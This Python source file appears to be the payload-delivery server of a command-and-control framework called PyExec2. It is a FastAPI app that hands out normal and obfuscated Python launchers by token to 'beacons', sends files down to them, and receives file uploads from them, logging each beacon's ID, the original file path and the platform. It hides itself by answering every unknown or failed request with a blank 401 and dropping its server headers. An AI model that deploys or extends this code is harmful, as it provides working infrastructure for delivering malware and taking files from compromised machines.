from __future__ import annotations

import argparse
import hashlib
import json
import re
import sys
import time
from collections import deque
from pathlib import Path

import uvicorn
from fastapi import FastAPI, Request
from fastapi.exceptions import RequestValidationError
from fastapi.responses import FileResponse, JSONResponse, PlainTextResponse, Response
from starlette.exceptions import HTTPException as StarletteHTTPException
from starlette.background import BackgroundTask

from .access_log import AccessLog, MAX_BODY_CAPTURE, build_access_entry
from .file_manager import FileTransferStore
from .file_store import now_iso
from .at_rest import read_encrypted_json

TOKEN_RE = re.compile(r"^[A-Za-z0-9_-]{8,256}$")


class DataPlaneAccessMiddleware:
    """Record every data-plane request without changing its response bytes."""

    CAPTURE_METHODS = {"POST", "PUT", "PATCH"}

    def __init__(self, app, access_log: AccessLog):
        self.app = app
        self.access_log = access_log

    async def __call__(self, scope, receive, send):
        if scope.get("type") != "http":
            return await self.app(scope, receive, send)
        method = str(scope.get("method") or "").upper()
        scheme = str(scope.get("scheme") or "http")
        path = str(scope.get("path") or "/")
        query = bytes(scope.get("query_string") or b"").decode("utf-8", "replace")
        header_map = {}
        for raw_key, raw_value in scope.get("headers") or []:
            try:
                header_map[raw_key.decode("latin-1").lower()] = raw_value.decode("latin-1")
            except Exception:
                continue
        host = header_map.get("host", "")
        client = scope.get("client") or ()
        client_ip = str(client[0]) if client else ""
        content_length = None
        raw_content_length = header_map.get("content-length", "")
        if raw_content_length.isdigit():
            content_length = int(raw_content_length)

        body_raw = bytearray()
        body_truncated = False
        replay: deque = deque()
        wrapped_receive = receive
        # Upload bodies are file contents, not request metadata. Never copy
        # them into the plaintext access-log preview.
        capture_body = method in self.CAPTURE_METHODS and not path.startswith("/u/")
        if capture_body:
            more = True
            while more and len(body_raw) < MAX_BODY_CAPTURE:
                message = await receive()
                if message.get("type") != "http.request":
                    replay.append(message)
                    more = False
                    break
                replay.append(message)
                chunk = message.get("body", b"") or b""
                if chunk and len(body_raw) < MAX_BODY_CAPTURE:
                    body_raw.extend(chunk[:MAX_BODY_CAPTURE - len(body_raw)])
                more = bool(message.get("more_body", False))
                if more and len(body_raw) >= MAX_BODY_CAPTURE:
                    body_truncated = True
            if content_length is not None and content_length > len(body_raw):
                body_truncated = True

            async def wrapped_receive():
                if replay:
                    return replay.popleft()
                return await receive()

        status = 0
        response_bytes = 0

        async def wrapped_send(message):
            nonlocal status, response_bytes
            if message.get("type") == "http.response.start":
                status = int(message.get("status", 0) or 0)
            elif message.get("type") == "http.response.body":
                response_bytes += len(message.get("body", b"") or b"")
            await send(message)

        started = time.monotonic()
        try:
            await self.app(scope, wrapped_receive, wrapped_send)
        except Exception:
            if not status:
                status = 500
            raise
        finally:
            meta = dict((scope.get("state") or {}).get("access_meta") or {})
            entry = build_access_entry(
                method=method,
                scheme=scheme,
                host=host,
                path=path,
                query=query,
                client_ip=client_ip,
                status=status or 500,
                response_bytes=response_bytes,
                duration_ms=(time.monotonic() - started) * 1000.0,
                meta=meta,
                user_agent=header_map.get("user-agent", ""),
                referer=header_map.get("referer", ""),
                content_type=header_map.get("content-type", ""),
                content_length=content_length,
                body_raw=bytes(body_raw),
                body_truncated=body_truncated,
            )
            try:
                self.access_log.append(entry)
            except Exception:
                pass


class StrictDataPlaneMethodMiddleware:
    """Return empty 401 for methods no data-plane endpoint ever accepts."""

    ALLOWED = {"GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS", "HEAD"}

    def __init__(self, app):
        self.app = app

    async def __call__(self, scope, receive, send):
        if scope.get("type") == "http" and str(scope.get("method") or "").upper() not in self.ALLOWED:
            await send({"type": "http.response.start", "status": 401, "headers": [(b"content-length", b"0")]})
            await send({"type": "http.response.body", "body": b""})
            return
        await self.app(scope, receive, send)


def create_payload_app(runtime_dir: Path) -> FastAPI:
    app = FastAPI(title="PyExec2 Payload Delivery", docs_url=None, redoc_url=None, openapi_url=None)
    app.router.redirect_slashes = False

    @app.exception_handler(StarletteHTTPException)
    async def data_plane_http_exception(request: Request, exc: StarletteHTTPException):
        return Response(status_code=401, content=b"", headers={"Content-Length": "0"})

    @app.exception_handler(RequestValidationError)
    async def data_plane_validation_exception(request: Request, exc: RequestValidationError):
        return Response(status_code=401, content=b"", headers={"Content-Length": "0"})

    @app.exception_handler(Exception)
    async def data_plane_unhandled_exception(request: Request, exc: Exception):
        return Response(status_code=401, content=b"", headers={"Content-Length": "0"})

    payload_dirs = [runtime_dir / "active_payloads", runtime_dir / "onboarding_downloads"]
    at_rest_data_dir = runtime_dir.parent / "data"
    file_store = FileTransferStore(runtime_dir)
    access_log = AccessLog(runtime_dir / "data_plane" / "access_log.jsonl")

    def mark(request: Request, kind: str, **extra) -> None:
        request.scope.setdefault("state", {})["access_meta"] = {"kind": kind, **extra}

    def data_plane_enabled() -> bool:
        config_path = runtime_dir / "data_plane" / "service.json"
        try:
            config = json.loads(config_path.read_text(encoding="utf-8"))
            return bool(config.get("enabled", False))
        except Exception:
            return False

    @app.get("/p/{token}")
    def payload(token: str, request: Request, variant: str = "normal"):
        if not TOKEN_RE.match(token) or not data_plane_enabled():
            mark(request, "payload_miss", reason="invalid_token" if not TOKEN_RE.match(token) else "data_plane_disabled")
            return Response(status_code=401)
        file_settings = file_store.get_settings()
        if file_settings.get("payload_download_ip_restricted"):
            client_ip = _client_ip(request)
            if not FileTransferStore.ip_in_list(client_ip, file_settings.get("ip_allowlist") or []):
                mark(request, "payload_miss", reason="ip_not_allowed")
                return Response(status_code=401)
        data = None
        for payload_dir in payload_dirs:
            path = payload_dir / f"{token}.json"
            try:
                data = read_encrypted_json(path, at_rest_data_dir)
                if data is None:
                    continue
                break
            except Exception:
                continue
        if data is None:
            mark(request, "payload_miss", reason="payload_not_found")
            return Response(status_code=401)
        record = data.get("record") or {}
        if record.get("revoked") or (float(record.get("expires_at") or 0) and float(record["expires_at"]) <= time.time()):
            mark(request, "payload_miss", reason="payload_revoked_or_expired", payload_id=record.get("id"))
            return Response(status_code=401)
        if variant == "obfuscated":
            source = record.get("_obfuscated_launcher")
        else:
            source = record.get("_normal_launcher") or data.get("source")
        if not isinstance(source, str) or not source:
            mark(request, "payload_miss", reason="payload_source_missing", payload_id=record.get("id"))
            return Response(status_code=401)
        mark(
            request,
            "payload_download",
            payload_id=record.get("id"),
            payload_name=record.get("name"),
            payload_type=record.get("payload_type") or "payload",
            beacon_id=record.get("beacon_id"),
            variant=variant,
        )
        return PlainTextResponse(
            source,
            media_type="text/x-python",
            headers={"Cache-Control": "no-store", "X-Content-Type-Options": "nosniff"},
        )

    def _client_ip(request: Request) -> str:
        return str(request.client.host) if request.client and request.client.host else ""

    @app.get("/d/{token}/{folder}/{filename}")
    async def file_download(token: str, folder: str, filename: str, request: Request):
        if not data_plane_enabled() or not TOKEN_RE.match(token) or not folder or not filename or not filename.endswith(".file"):
            mark(request, "file_miss", reason="invalid_ticket_or_path")
            return Response(status_code=401)
        ticket = file_store.find_ticket(token)
        if not FileTransferStore.ticket_valid(ticket, "download"):
            mark(request, "file_miss", reason="ticket_invalid")
            return Response(status_code=401)
        if not file_store.ip_allowed(ticket, _client_ip(request)):
            mark(request, "file_miss", reason="ip_not_allowed")
            return Response(status_code=401)
        artifact = file_store.artifact_by_location(folder, filename)
        if not artifact:
            mark(request, "file_miss", reason="artifact_not_found", folder=folder, filename=filename)
            return Response(status_code=401)
        path = file_store.artifact_path(str(artifact.get("artifact_id", "")))
        if not path.is_file():
            mark(request, "file_miss", reason="artifact_file_missing", artifact_id=artifact.get("artifact_id"))
            return Response(status_code=401)
        try:
            if not path.resolve().is_relative_to(file_store.blobs_dir.resolve()):
                mark(request, "file_miss", reason="artifact_path_invalid")
                return Response(status_code=401)
            max_bytes = int(ticket.get("max_bytes") or 0)
            if max_bytes > 0 and path.stat().st_size > max_bytes:
                mark(request, "file_miss", reason="artifact_too_large", artifact_id=artifact.get("artifact_id"))
                return Response(status_code=401)
        except Exception:
            mark(request, "file_miss", reason="artifact_check_failed")
            return Response(status_code=401)
        reservation = file_store.reserve_ticket(token)
        if not reservation:
            mark(request, "file_miss", reason="ticket_unavailable")
            return Response(status_code=401)
        _, reservation_id = reservation
        if not file_store.commit_ticket(token, reservation_id):
            mark(request, "file_miss", reason="ticket_commit_failed")
            return Response(status_code=401)
        mark(
            request,
            "file_download",
            artifact_id=artifact.get("artifact_id"),
            folder=folder,
            filename=filename,
            file_name=artifact.get("name"),
            beacon_id=ticket.get("beacon_id"),
        )
        background = None
        if artifact.get("ephemeral"):
            background = BackgroundTask(file_store.delete_artifact, str(artifact.get("artifact_id", "")))
        return FileResponse(
            path,
            media_type="application/octet-stream",
            filename=filename,
            headers={
                "Cache-Control": "no-store",
                "X-Content-Type-Options": "nosniff",
                "X-File-SHA256": str(artifact.get("sha256", "")),
                "X-Artifact-ID": str(artifact.get("artifact_id", "")),
            },
            background=background,
        )

    @app.put("/u/{token}/")
    @app.post("/u/{token}/")
    async def file_upload(token: str, request: Request):
        if not data_plane_enabled() or not TOKEN_RE.match(token):
            mark(request, "upload_miss", reason="invalid_ticket_or_plane")
            return Response(status_code=401)
        ticket = file_store.find_ticket(token)
        if not FileTransferStore.ticket_valid(ticket, "upload"):
            mark(request, "upload_miss", reason="ticket_invalid")
            return Response(status_code=401)
        if not file_store.ip_allowed(ticket, _client_ip(request)):
            mark(request, "upload_miss", reason="ip_not_allowed")
            return Response(status_code=401)
        max_bytes = int(ticket.get("max_bytes") or 0)
        content_length = request.headers.get("content-length")
        if content_length:
            try:
                if max_bytes and int(content_length) > max_bytes:
                    mark(request, "upload_miss", reason="payload_too_large")
                    return Response(status_code=401)
            except ValueError:
                mark(request, "upload_miss", reason="invalid_content_length")
                return Response(status_code=401)
        reservation = file_store.reserve_ticket(token)
        if not reservation:
            mark(request, "upload_miss", reason="ticket_unavailable")
            return Response(status_code=401)
        ticket, reservation_id = reservation
        raw_name = request.headers.get("x-file-name") or request.headers.get("content-disposition") or "upload"
        if "filename=" in raw_name:
            raw_name = raw_name.split("filename=", 1)[1].strip().strip('\"')
        try:
            from urllib.parse import unquote
            raw_name = unquote(raw_name)
        except Exception:
            pass
        folder = file_store.random_folder()
        storage_filename = file_store.storage_name(raw_name)
        temp = file_store.new_temp_path("beacon_upload")
        digest = hashlib.sha256()
        total = 0
        try:
            with temp.open("wb") as handle:
                async for chunk in request.stream():
                    if not chunk:
                        continue
                    total += len(chunk)
                    if total > max_bytes:
                        raise ValueError("upload too large")
                    digest.update(chunk)
                    handle.write(chunk)
            artifact = file_store.create_artifact_from_temp(
                temp,
                name=raw_name,
                size=total,
                sha256=digest.hexdigest(),
                source="beacon",
                beacon_id=str(ticket.get("beacon_id", "")),
                source_ip=_client_ip(request),
                original_path=str(ticket.get("original_path", "")),
                platform=str(ticket.get("platform", "")),
                folder=folder,
                filename=storage_filename,
            )
            if not file_store.commit_ticket(token, reservation_id):
                file_store.delete_artifact(artifact["artifact_id"])
                mark(request, "upload_miss", reason="ticket_commit_failed")
                return Response(status_code=401)
            mark(
                request,
                "file_upload",
                artifact_id=artifact["artifact_id"],
                folder=folder,
                filename=storage_filename,
                file_name=artifact.get("name"),
                file_size=total,
                beacon_id=ticket.get("beacon_id"),
            )
            return JSONResponse({
                "ok": True,
                "artifact_id": artifact["artifact_id"],
                "folder": folder,
                "filename": storage_filename,
                "size": total,
                "sha256": digest.hexdigest(),
            })
        except Exception:
            temp.unlink(missing_ok=True)
            file_store.release_ticket(token, reservation_id)
            mark(request, "upload_miss", reason="upload_failed")
            return Response(status_code=401)

    @app.api_route("/{path:path}", methods=["GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS"])
    def deny(path: str, request: Request):
        mark(request, "unmatched", reason="route_not_found")
        return Response(status_code=401, content=b"", headers={"Content-Length": "0"})

    app.add_middleware(DataPlaneAccessMiddleware, access_log=access_log)
    app.add_middleware(StrictDataPlaneMethodMiddleware)
    return app


def main() -> None:
    parser = argparse.ArgumentParser(description="PyExec2 payload delivery server")
    parser.add_argument("--host", default="0.0.0.0")
    parser.add_argument("--port", type=int, default=61325)
    parser.add_argument("--runtime-dir", default="runtime")
    args = parser.parse_args()
    runtime_dir = Path(args.runtime_dir).resolve()
    print(f"PyExec2 payload delivery: http://{args.host}:{args.port}", flush=True)
    uvicorn.run(
        create_payload_app(runtime_dir),
        host=args.host,
        port=args.port,
        log_level="info",
        server_header=False,
        date_header=False,
    )


if __name__ == "__main__":
    main()
